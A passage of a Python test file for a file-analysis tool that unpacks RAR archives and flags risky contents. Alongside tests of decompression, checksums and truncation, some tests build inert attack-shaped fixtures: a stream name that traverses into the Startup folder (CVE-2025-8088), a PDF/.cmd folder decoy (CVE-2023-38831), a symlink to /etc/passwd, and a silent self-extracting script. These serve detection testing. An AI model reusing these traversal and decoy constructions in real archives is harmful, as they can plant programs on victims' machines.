        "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"
        "irrsDdPUETXcMYliFrAPdPb/V8rMJIA=",
}


def _finding_of(report, key):
    return next(f for f in report.findings if f["key"] == key)


def _rar_contents(data):
    archive = rar.Archive(io.BytesIO(data))
    out = {}
    for member, content in archive.contents(archive.readable, lambda: False):
        data = content.readall()
        out[member.name] = (data, content.sound)
    return out


@pytest.mark.parametrize("name", list(_RARS))
def test_every_way_rar_packs_a_file_is_unpacked(name):
    files, found = _rar_files(), _rar_contents(base64.b64decode(_RARS[name]))
    assert found and all(sound for _, sound in found.values())
    assert {n: hashlib.sha256(d).hexdigest() for n, (d, _) in found.items()} == \
        {n: hashlib.sha256(files[n]).hexdigest() for n in found}


def test_the_archives_above_use_what_they_are_named_for(monkeypatch):
    """So that a filter nothing uses any more is not one nobody tests."""
    used, three, five, start = set(), rarlz._filter_3, rarlz._filter_5, ppmd.Model.start
    monkeypatch.setattr(rarlz, "_filter_3", lambda n, r: (used.add(n), three(n, r))[1])
    monkeypatch.setattr(rarlz, "_filter_5", lambda k, c: (used.add(k), five(k, c))[1])
    monkeypatch.setattr(ppmd.Model, "start", lambda s, *a: (used.add("text"), start(s, *a))[1])
    for data in _RARS.values():
        _rar_contents(base64.b64decode(data))
    assert used == {*rarlz._PROGRAMS.values(), "text", 0, 1, 2}


def test_what_each_filter_makes_of_noise_is_what_it_did():
    """As it was when 3,342 files packed by RAR itself all came out right."""
    noise = random.Random(4545).randbytes(6000)
    made = {
        "calls": rarlz._calls(bytearray(noise + b"\xe8\xf0\xff\xff\xff" * 40), 0xFFFF00, False, False),
        "jumps": rarlz._calls(bytearray(noise + b"\xe9\x10\x00\x00\x00" * 40), 0xFFFF00, True, True),
        "itanium": rarlz._itanium(bytearray(noise), 4096),
        "differences": rarlz._differences(bytearray(noise), 7),
        "picture": rarlz._picture(bytearray(noise), 93, 1),
        "sound": rarlz._sound(bytearray(b >> 3 | (b & 1) * 0xE0 for b in noise), 3)}
    assert {k: hashlib.sha256(v).hexdigest()[:16] for k, v in made.items()} == {
        "calls": "5a39c66308af830c",
        "jumps": "c104583b4a5b53d8",
        "itanium": "1c898e5bdff69ed6",
        "differences": "97969192014c0c04",
        "picture": "11aaf33b007d7e6e",
        "sound": "954c38ed8eac311e"}


def test_a_filter_that_is_not_rars_own_is_not_run(monkeypatch):
    """Which one it is, for what of the output, and with what settings, all
    packed by the bit; `program` is a stand-in for one of RAR's."""
    program = b"abcd"

    def asked(known):
        monkeypatch.setattr(rarlz, "_PROGRAMS", known)
        bits = "000000" + "000101" + "10" + f"{600:016b}" + "0000001" + "000011" + "000100"
        bits += "".join(f"{b:08b}" for b in program)
        bits += "0" * (-len(bits) % 8)
        code = bytes(int(bits[i:i + 8], 2) for i in range(0, len(bits), 8))
        rest = iter((bytes((0x80 | 0x40 | 0x20 | 0x10 | 6, len(code) - 7)) + code, b""))
        packed, unpacker = rarlz._Bits(lambda: next(rest, b"")), rarlz.Rar3()
        unpacker._program_of(packed, packed.get)
        return unpacker._out.filters
    (start, size, work), = asked({(4, zlib.crc32(program)): "differences"})
    assert (start, size) == (258 + 5, 600)
    assert work(bytearray(b"\xff\xff\xfe\xfe\x01\x01"), 0) == bytearray((1, 2, 255, 2, 4, 254))
    with pytest.raises(rarlz.Unknown):
        asked({})


def test_the_window_is_let_go_of_and_the_place_in_the_file_is_not():
    out = rarlz._Output()
    out.file(1 << 17, False)
    for i in range(40):
        out.window += bytes([i]) * 200_000
        assert out.ready() == bytes([i]) * 200_000
        assert len(out.window) < 2 << 20
    seen = []
    out.add(0, 10, lambda data, at: (seen.append(at), data)[1])
    out.window += bytes(10)
    out.ready()
    out.file(1 << 17, True)         # the next file of a solid archive
    out.add(3, 10, lambda data, at: (seen.append(at), data)[1])
    out.window += bytes(20)
    out.ready()
    assert seen == [8_000_000, 3]
    with pytest.raises(rarlz.Broken):
        out.copy(7_000_000, 5)
    out.file(1 << 17, False)
    out.window += b"ab"
    out.copy(5, 6)                  # RAR has zeros before the first byte
    assert out.window == b"ab\0\0\0ab\0"
    out.add(0, 10, lambda data, at: data)
    with pytest.raises(rarlz.Broken):
        out.ready(final=True)
    with pytest.raises(rarlz.Broken):
        rarlz._table([1, 1, 1])


def test_calls_in_an_arm_program_are_put_back():
    code = _rar_files()["arm.elf"][52:]
    packed = bytearray(code)
    for i in range(0, len(code) - 3, 4):
        if code[i + 3] == 0xEB:
            value = int.from_bytes(code[i:i + 3], "little") + (1000 + i) // 4
            packed[i:i + 3] = (value & 0xFFFFFF).to_bytes(3, "little")
    assert packed != code and rarlz._arm(packed, 1000) == code


@pytest.mark.parametrize("name", ["rar 5, solid", "rar 4, solid", "rar 4, text"])
def test_a_rar_is_opened_and_each_file_in_it_analysed(write, name):
    report = analyse(write("order.rar", base64.b64decode(_RARS[name])))
    files = _rar_files()
    archive = report.data["archive"]
    assert report.data["filetype"]["family"] == "rar" and not archive["parse_errors"]
    found = {c.data["hashes"]["sha256"] for c in report.children}
    assert found == {_sha256_of(files[e["name"]]) for e in archive["entries"] if e["staged"]}
    assert len(found) >= 2 and not report.is_unfinished


@pytest.mark.parametrize("make", [
    lambda files: _rar5([_rar5_file(n, d) for n, d in files]),
    lambda files: _rar4([_rar4_file(n, d) for n, d in files])], ids=["5", "4"])
def test_a_program_in_a_rar_is_analysed_in_the_mail_behind_a_program_and_inside_one(write, make):
    archive = make([("a.txt", _TEXT), ("invoice.exe", _HELD)])
    for name, data in (("a.rar", archive), ("a.exe", _STUB + archive),
                       ("b.exe", _STUB + bytes(5000) + archive + bytes(900)),
                       ("c.exe", build_pe(imports=DEMO_IMPORTS, sections=[
                           (".text", SECTION_CODE, _quiet(0x2000)), (".data", SECTION_DATA, bytes(600) + archive + bytes(900))]))):
        report = analyse(write(name, data))
        assert _sha256_of(_HELD) in {c.data["hashes"]["sha256"] for c in report.children}, name
        assert any(f["key"] == "self_extracting" for f in report.findings) == name.endswith(".exe")


def test_a_solid_rar_is_unpacked_up_to_what_is_wanted():
    """Each file goes on from the one before, wanted or not, and none after
    the last wanted one is unpacked."""
    archive = rar.Archive(io.BytesIO(base64.b64decode(_RARS["rar 5, solid"])))
    names = [m.name for m in archive.members if m.packed]
    began, real = [], rarlz.Rar5.file

    def file(self, take, keep, goes_on, wide=False):
        began.append(goes_on)
        return real(self, take, keep, goes_on, wide)
    rarlz.Rar5.file = file
    try:
        got = {m.name: c.readall() for m, c in archive.contents(lambda m: m.name == names[2], lambda: False)}
    finally:
        rarlz.Rar5.file = real
    assert got == {names[2]: _rar_files()[names[2]]} and began == [False, True, True]


def test_a_rar_that_is_cut_gives_what_there_is_and_nothing_made_up():
    files = _rar_files()
    for name, data in _RARS.items():
        data = base64.b64decode(data)
        for cut in range(len(data) // 5, len(data) - 8, 97):
            try:
                archive = rar.Archive(io.BytesIO(data[:cut]))
            except ValueError:      # in the first header
                continue
            for member, content in archive.contents(archive.readable, lambda: False):
                out = bytearray()
                with contextlib.suppress(ValueError, EOFError):
                    while piece := content.read(4096):
                        out += piece
                assert files[member.name].startswith(out), (name, cut)
                assert content.sound or len(out) < member.size or not member.size


def test_a_file_that_is_not_what_the_rar_says_is_analysed_and_said(write):
    for data in (_rar5([_rar5_file("a.exe", _HELD, crc=1)]), _rar4([_rar4_file("a.exe", _HELD, crc=1)]),
                 _rar5([_rar5_file("a.exe", _HELD, extra=[(2, bytes(33))])])):
        report = analyse(write("a.rar", data))
        assert _sha256_of(_HELD) in {c.data["hashes"]["sha256"] for c in report.children}
        assert "do not have the checksum" in " ".join(report.thin().values())


def test_what_is_opened_is_not_called_hot_as_well():
    """What is random in one of these is a member, and judged as that."""
    for family in ("zip", "7z", "rar", "cab", "xz"):
        assert family in DEFAULT_CONFIG["compressed_families"]
        assert family in DEFAULT_CONFIG["member_analysed_families"]


def test_a_rar_with_a_password_is_counted_and_said(write):
    whole = analyse(write("a.rar", _rar5_data(b"", encrypted=True)))
    assert "not even names" in " ".join(whole.thin().values())
    names = analyse(write("b.rar", _rar4([], flags=0x80)))
    assert "not even names" in " ".join(names.thin().values())
    one = analyse(write("c.rar", _rar5([_rar5_file("a.exe", _HELD, extra=[(1, bytes(40))]),
                                        _rar5_file("b.txt", _TEXT)])))
    four = analyse(write("d.rar", _rar4([_rar4_file("a.exe", _HELD, flags=0x8004), _rar4_file("b.txt", _TEXT)])))
    for report in (whole, names, one, four):
        assert _finding_of(report, "archive_encrypted")["severity"] == "low"
    for report in (one, four):
        assert [c.filename for c in report.children] == ["b.txt"]
        assert report.data["archive"]["encrypted_members"] == 1


def test_a_stream_whose_name_leads_out_of_its_file_is_at_the_gate(write):
    """CVE-2025-8088: WinRAR wrote it where the name says."""
    def packed(stream):
        return _rar5([_rar5_file("cv.pdf", _TEXT),
                      _rar5_file("STM", _HELD, kind=3, extra=[(7, stream.encode())], flags=0x20)])
    for stream in (":..\\..\\Startup\\up.exe", ":..\\up.exe", ":x/../../up.exe"):
        report = analyse(write("a.rar", packed(stream)))
        assert _finding_of(report, "archive_path_traversal")["severity"] == "high", stream
        assert _sha256_of(_HELD) in {c.data["hashes"]["sha256"] for c in report.children}
    report = analyse(write("b.rar", packed(":Zone.Identifier")))
    assert "archive_path_traversal" not in {f["key"] for f in report.findings}
    assert [e["name"] for e in report.data["archive"]["entries"]] == ["cv.pdf", "cv.pdf:Zone.Identifier"]
    old = _rar4([_rar4_file("cv.pdf", _TEXT), _rar4_file("STM", _HELD, kind=0x7A, tail=":..\\up.exe".encode("utf-16-le"))])
    assert _finding_of(analyse(write("c.rar", old)), "archive_path_traversal")


@pytest.mark.parametrize("make", [
    lambda files: _rar5([_rar5_file(n, d) for n, d in files]),
    lambda files: _rar4([_rar4_file(n.replace("/", "\\"), d) for n, d in files]), _zip_bytes], ids=["rar 5", "rar 4", "zip"])
def test_a_folder_named_as_the_file_beside_it_is_at_the_gate(write, make):
    """CVE-2023-38831: opening the file ran the script in the folder."""
    lure = [("cv.pdf ", b"%PDF-1.4"), ("cv.pdf /cv.pdf .cmd", b"@echo hello")]
    found = _finding_of(analyse(write("a.rar", make(lure))), "archive_folder_decoy")
    assert found["severity"] == "medium"
    for files in ([("cv.pdf", _TEXT), ("cv/cv.pdf.cmd", _TEXT)], [("a", _TEXT), ("a/readme.txt", _TEXT)],
                  [("cv.pdf /cv.pdf .cmd", _TEXT)], [("tool", _TEXT), ("tool/setup.exe", _TEXT)]):
        report = analyse(write("b.rar", make(files)))
        assert "archive_folder_decoy" not in {f["key"] for f in report.findings}, files


def test_what_a_self_extracting_rar_starts_is_said(write):
    script = b";The comment below contains SFX script commands\r\nSetup=up.exe /q\r\nSilent=1\r\nDelete=a.txt\r\n"
    for data in (_rar5([_rar5_file("CMT", script, kind=3), _rar5_file("up.exe", _HELD)]),
                 _rar4([_rar4_file("CMT", script, kind=0x7A), _rar4_file("up.exe", _HELD)])):
        report = analyse(write("a.exe", _STUB + data))
        found = _finding_of(report, "sfx_starts_by_itself")
        assert found["severity"] == "low" and "shows nothing" in found["detail"]
        assert "up.exe" not in found["detail"]
        assert report.data["archive"]["rar_script"] == {"starts": 1, "deletes": 1, "silent": True}
        assert "archive script.txt" in [c.filename for c in report.children]
        # Without a program in front of it a comment is only a comment.
        report = analyse(write("a.rar", data))
        assert "sfx_starts_by_itself" not in {f["key"] for f in report.findings}
        assert "archive comment.txt" in [c.filename for c in report.children]
    quiet = _rar5([_rar5_file("CMT", b"Title=Up\nSetup=\nSilent=0\n", kind=3), _rar5_file("up.exe", _HELD)])
    assert "sfx_starts_by_itself" not in {f["key"] for f in analyse(write("b.exe", _STUB + quiet)).findings}
    loud = _rar5([_rar5_file("CMT", "Setup=up.exe\n".encode("utf-16-le"), kind=3), _rar5_file("up.exe", _HELD)])
    assert "shows nothing" not in _finding_of(analyse(write("c.exe", _STUB + loud)), "sfx_starts_by_itself")["detail"]


def test_one_volume_of_a_rar_is_read_as_far_as_it_goes(write):
    first = _rar5([_rar5_file("a.txt", _TEXT), _rar5_file("up.exe", _HELD[:9000], flags=0x10, size=len(_HELD))], volume=1)
    report = analyse(write("a.part1.rar", first))
    assert _sha256_of(_HELD[:9000]) in {c.data["hashes"]["sha256"] for c in report.children}
    assert "another volume" in " ".join(report.thin().values())
    second = _rar4([_rar4_file("up.exe", _HELD[9000:], flags=0x8001, size=len(_HELD)), _rar4_file("a.txt", _TEXT)], flags=1)
    report = analyse(write("a.part2.rar", second))
    assert [c.filename for c in report.children] == ["a.txt"]
    assert "begin in the one before" in " ".join(report.thin().values())


def test_links_in_a_rar_are_named_and_not_followed(write):
    links = _rar5([_rar5_file("a.txt", b"", extra=[(5, b"\x01\x00\x0b/etc/passwd")]), _rar5_file("b.txt", _TEXT)])
    old = _rar4([_rar4_file("a.txt", b"/etc/passwd", system=3, attributes=0o120777 << 0), _rar4_file("b.txt", _TEXT)])
    for data in (links, old):
        report = analyse(write("a.rar", data))
        assert _finding_of(report, "archive_link_entry")
        assert [c.filename for c in report.children] == ["b.txt"]


def test_a_header_whose_checksum_is_wrong_is_read_and_said(write):
    for data in (_rar5([_rar5_file("up.exe", _HELD)]), _rar4([_rar4_file("up.exe", _HELD)])):
        data = data.replace(b"up.exe", b"in.exe")
        report = analyse(write("a.rar", data))
        assert _sha256_of(_HELD) in {c.data["hashes"]["sha256"] for c in report.children}
        assert "1 header(s) do not have the checksum" in " ".join(report.thin().values())


def test_after_a_file_that_breaks_the_rest_of_a_solid_rar_is_not_guessed_at():
    data = bytearray(base64.b64decode(_RARS["rar 5, solid"]))
    first = next(m for m in rar.Archive(io.BytesIO(data)).members if m.size)
    data[first.offset + 1] ^= 1         # the check of its first block
    archive, said = rar.Archive(io.BytesIO(data)), []
    for _, content in archive.contents(archive.readable, lambda: False):
        with pytest.raises(rarlz.Broken) as caught:
            content.readall()
        said.append(str(caught.value))
    assert len(said) == 4 and set(said) == {"a block whose check does not hold"}


def test_a_file_is_as_long_as_the_rar_says():
    for data in (_rar5([_rar5_file("a.txt", b"abcdef", size=3, crc=zlib.crc32(b"abc"))]),
                 _rar4([_rar4_file("a.txt", b"abcdef", size=3, crc=zlib.crc32(b"abc"))])):
        assert _rar_contents(data) == {"a.txt": (b"abc", True)}
    unknown = _rar5([_rar5_file("a.txt", b"abcdef", size=0, file_flags=4 | 8)])
    assert _rar_contents(unknown) == {"a.txt": (b"abcdef", True)}
    large = _rar4_block(0x74, 0x8100, struct.pack("<IIBIIBBHIII", 0, 7, 2, 0, 0, 29, 0x33, 1, 0x20, 0, 5) + b"b")
    assert rar.Archive(io.BytesIO(_rar4([large]))).members[0].size == 5 << 32 | 7


@pytest.mark.parametrize("name", ["rar 4, far back", "rar 5, far back"])
def test_a_rar_that_breaks_leaves_nothing_in_memory(name):
    """An error that is kept used to keep the window it happened in."""
    data = base64.b64decode(_RARS[name])
    gc.collect()
    gc.disable()
    try:
        tracemalloc.start()
        for _ in range(6):
            archive = rar.Archive(io.BytesIO(data[:-300]))
            for _, content in archive.contents(archive.readable, lambda: False):
                with contextlib.suppress(ValueError, EOFError):
                    while content.read(65536):
                        pass
        assert tracemalloc.get_traced_memory()[0] < 400_000
    finally:
        tracemalloc.stop()
        gc.enable()


def test_a_size_no_file_has_does_not_lose_the_files_before_it(write):
    huge = _rar4_block(0x74, 0x8100, struct.pack("<IIBIIBBHIII", 0xFFFFFFFF, 5, 2, 0, 0, 29, 0x33, 1, 0x20, 0xFFFFFFF0, 0) + b"b")
    for data in (_rar4([_rar4_file("up.exe", _HELD), huge]),
                 _rar5([_rar5_file("up.exe", _HELD), _rar5_block(b"\x02\x02" + _vint5(1 << 66) + b"\x00\x05\x00\x00\x00\x01b")])):
        assert len(rar.Archive(io.BytesIO(data)).members) == 2
        report = analyse(write("a.rar", data))
        assert _sha256_of(_HELD) in {c.data["hashes"]["sha256"] for c in report.children}


def test_what_is_wrong_behind_the_end_of_a_file_costs_the_next_one_nothing():
    packed = rar.Archive(io.BytesIO(base64.b64decode(_RARS["rar 4, text"])))
    words = next(m for m in packed.members if m.name == "words.txt")
    good = packed._read(words.offset, words.packed)
    # Text to be packed with a model that was never begun, after nothing.
    data = _rar4([_rar4_file("a.txt", b"\x80" * 8, method=0x33, size=0),
                  _rar4_file("words.txt", good, flags=0x8010, method=0x33, size=words.size, crc=words.crc)])
    assert _rar_contents(data) == {"words.txt": (_rar_files()["words.txt"], True)}


def test_what_rar_1_packed_is_said_not_to_be_read(write):
    data = _rar4([_rar4_file("a.exe", _HELD, version=15, method=0x33), _rar4_file("b.txt", _TEXT, version=15)])
    report = analyse(write("a.rar", data))
    assert [c.filename for c in report.children] == ["b.txt"]
    assert "older than RAR 2" in " ".join(report.thin().values())


#: By RAR 2 itself, from the tests of the `rarfile` project (ISC licence).
_BY_RAR_2 = (
    "UmFyIRoHAG+Xc0AADQAAAAAAAADJxnSAgCgAEQAAAAQAAAADqGUyfguw71wUMwgAtIEAAGZpbGUudHh0AAQAAAAA"
    "AAAAiu6Cr/4h3WjDH3cAgBIACAAAAAEBAAQABAByb290cm9vdGTYeADAGgACAgAAFAEAAQAAAFByb3RlY3QhrH9S"
    "YXIhGgcAb5dzQAANAAAAAAAAAMnGdICAKAARAAAABAAAAAOoZTJ+C7DvXBQzCAC0gQAAZmlsZS50eHQABAAAAAAA"
    "AACK7oKv/iHdaMMfdwCAEgAIAAAAAQEABAAEAHJvb3Ryb290AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==")
_COMMENT_BY_RAR_2 = (
    "UmFyIRoHAL0BcwIAMwAAAAAAAAD4BXUAACYACgAUNO5QEABMAAAAAAABCm2gqCufB5X+B6ujga2pgG3PdAiAQgAH"
    "AAAABwAAAAC6fRl6bgNjPRQwCQAgAAAARklMRTEuVFhUIVF1AAAZAAwADzDeWWZpbGUxY29tbWVudGZpbGUxDQpY"
    "L3QIgEIABwAAAAcAAAAA48NfeHEDYz0UMAkAIAAAAEZJTEUyLlRYVK1kdQAAGQAMAA8wPV5maWxlMmNvbW1lbnRm"
    "aWxlMg0K")


def test_what_rar_2_itself_packed_is_read():
    assert _rar_contents(base64.b64decode(_BY_RAR_2)) == {"file.txt": (b"foo\n", True)}
    archive = rar.Archive(io.BytesIO(base64.b64decode(_COMMENT_BY_RAR_2)))
    assert archive.comment(lambda: False) == b"RARcomment"


#: Packed for this, and found right by unRAR 7: sound that changes its number of
#: channels and to text and back, and sound for which the guess adapts as far as
#: it may, both ways.
_RAR_2_SWITCHES = (
    "UmFyIRoHADvQcwgADQAAAAAAAAAJynSAgCkA2AUAAA0OAAAChavHwwAAACEUMwkAIAAAAG5vaXNlLndhdvNlBiIA"
    "AAAAACSIxYMDhTwsxV2IHAlo4SBFsmJkHY2ZMDNWzB4QTL/lmC7/gLL73f+0ezsQdibsWV2GoRakXgZFSL0goYmM"
    "/6MWLswKGHEXETZx97v/aPbe1ihogZtApnGkjARM15otLfwkxQ0QFkBTO26Y0CJmvMKkehJiho4a5EKZ23SMBEws"
    "YVNA8oRRw5Xjv37RwOvUSbW9Ysdfeqzqgjd3dZXj5ls0CJoHyoijn68I8QI3dnsKnLUYQImge2VvXbxjY3vb6gWr"
    "nyuk0QCkQAzwAQ5rhfPa5hH+FhBYUWFWEEFnYxdGWcXvtBYWF0EuX5hYQAeAdBOqII5OLoijih45q/3xTmL6KYPO"
    "cVH6YoHf/dHn7xerBwOo0w1A1mTeoeKUUIftDa0kmoZWgojWGMqF6EnrnWxHtYNdmRlLNz5ZxVZTAeYASohszmCc"
    "Bf6lvCMCPpFyPlRHdOInHYDoxnAH6G2BFxXtICHwCMAAAAAAAAAMX9swBhCBopunROZwCIiAZAAAAAAGWcgRBlI/"
    "1oXSz9n39/+eTp06dOnTpU6dKlSpUlJSFIKQAAAAAZIZJkslkJZZAGMBjGMYxjGMYxjAYwAYWAWFhMIYQAAAAAoC"
    "gQQQhCERCIiIiIiEREREQiEIQgggIBAAAAAAMIYTCwsAsaAGmgaaaaaaaaAAAWALFgTFiYmIwhhAAAAACAQEEEIQ"
    "hEQiIiIiIiEREREIhCEIIICAQAAAAADCGEwsLALGgBpoGmmmmmmmmmmABYAsWBMWJiYjEGEAAAAAIBAQQQhCERCI"
    "iIiIiIREREQiEIQgggIBAAAAAAMIYTCwsAsaAGmgaaAAAAAAWALFgWJiYmIxBiAAAAACAQEEEIQhEQiIiIiIiIRE"
    "REIhCEIIICAQAAAAADEGIxMTFiYFiwBYAAAAAAAsAWLAsTExMRiDEAAAAAEAgQIIQhCIhEREREREQiIiIRCEIQQQ"
    "EAgAAAAAGQMhkZGTJkyZMsssmWWWWWWAAABYAsWBYmJiYjCGEAAAAAIBB7BAAAqEQAAAAKYe5ZnnuWRiWmglGVmG"
    "SSKKL4kpBNYWKkXzCKxQbCIgsEGgcoiyrBxiwgYLFHCLCcInFqL+iFK1EpzI90w/u+P2edzCBiw3+V4sKYQKcJd9"
